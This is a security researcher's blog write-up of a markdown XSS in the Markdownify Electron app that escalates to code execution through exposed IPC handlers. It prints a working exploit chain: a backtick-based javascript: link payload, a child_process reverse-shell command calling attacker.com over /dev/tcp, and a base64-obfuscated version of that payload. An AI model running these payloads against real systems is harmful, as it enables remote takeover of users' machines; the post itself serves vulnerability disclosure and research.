---
title: "Pwning the Parser: Turning Markdown XSS into Electron RCE"
date: "2025-02-18"
description: "How i got full code execution on a system by exploiting markdownify desktop app"
tags: ["XSS", "RCE"]
thumbnail: "/images/blog/pwning-the-parsers.png"
---
# Pwning the Parser: Turning Markdown XSS into Electron RCE
Most of the docuement based applications support markdown. In-fact markdown is the most preffered format we use for writing any docuement. Then again as markdown supports veriety of text formatting the most basic support is rich text format , it can also include html formatting and if needed custom applications extend normal markdown with templating to bayond it;s capabilities. **The more feature there is the bigger the attack surface gets**

    To get to know the architecture of markdown parsers in production grade applications i started to look into different open-soruce projects that implement markdown parsing and display.

--------------------
>The first project i looked into was http://mistune.lepture.com/ it was pretty much audited with no security issues that i could think of (as it is a library , the implementation decides how safe it is - not the library it-self) mistune also does a pretty good job of providing features for security.

Then i looked into https://markdownify.js.org/ 

Downloaded Markdownify -> Looked At The Code -> And VULNS EVERYWHERE..... (Aribtrary pdf exports with no iframe checks, Arbitrary file write)

### And the most important one 
Entire ipcHandler was exposed to the renderer process. All you need is just a XSS to get Full code execution to the system
![code image](/images/blog/pwning-the-parsers-img-2.png)

## Looking for XSS
At firts i tried simple `[test xss](javascript:alert(1))` 
The brackets in alert(1) break the markdown parser. It considers `alert(1` as part of url  , `)` as the closing bracket for md syntax and the last `)` as extra text. 

- Then i checked if escaping the brackets would work `[test xss](javascript:alert\(1\))`  , still didn't work.

### The only way to execute javascipt functions would be without `()`
- ``[test xss](javascript:alert`1`)``
![alt text](/images/blog/pwning-the-parsers-img-3.png)

## CRAFTING THE EXPLOIT
```
javascript:document.write(require("child_process").exec("bash -c 'exec bash -i &>/dev/tcp/attacker.com/12345 <&1'", function(error, stdout, stderr){ alert(stdout); });)
```
Didn't work due to parsing issues with markdown.

Solution - base64 encode the payload
```javascript
javascript:document.write`${atob`PHNjcmlwdD5yZXF1aXJlKCJjaGlsZF9wcm9jZXNzIikuZXhlYygiYmFzaCAtYyAnZXhlYyBiYXNoIC1pICY+L2Rldi90Y3AvMTI3LjAuMC4xLzEyMzQ1IDwmMSciLCBmdW5jdGlvbihlcnJvciwgc3Rkb3V0LCBzdGRlcnIpeyBhbGVydChzdGRvdXQpOyB9KTs8L3NjcmlwdD4=`}`
```

# VIDEO POC
<div style="padding:56.25% 0 0 0;position:relative;"><iframe src="https://player.vimeo.com/video/1173552392?badge=0&amp;autopause=0&amp;player_id=0&amp;app_id=58479" frameborder="0" allow="autoplay; fullscreen; picture-in-picture; clipboard-write; encrypted-media; web-share" referrerpolicy="strict-origin-when-cross-origin" style="position:absolute;top:0;left:0;width:100%;height:100%;" title="MARKDOWNIFY"></iframe></div><script src="https://player.vimeo.com/api/player.js"></script>

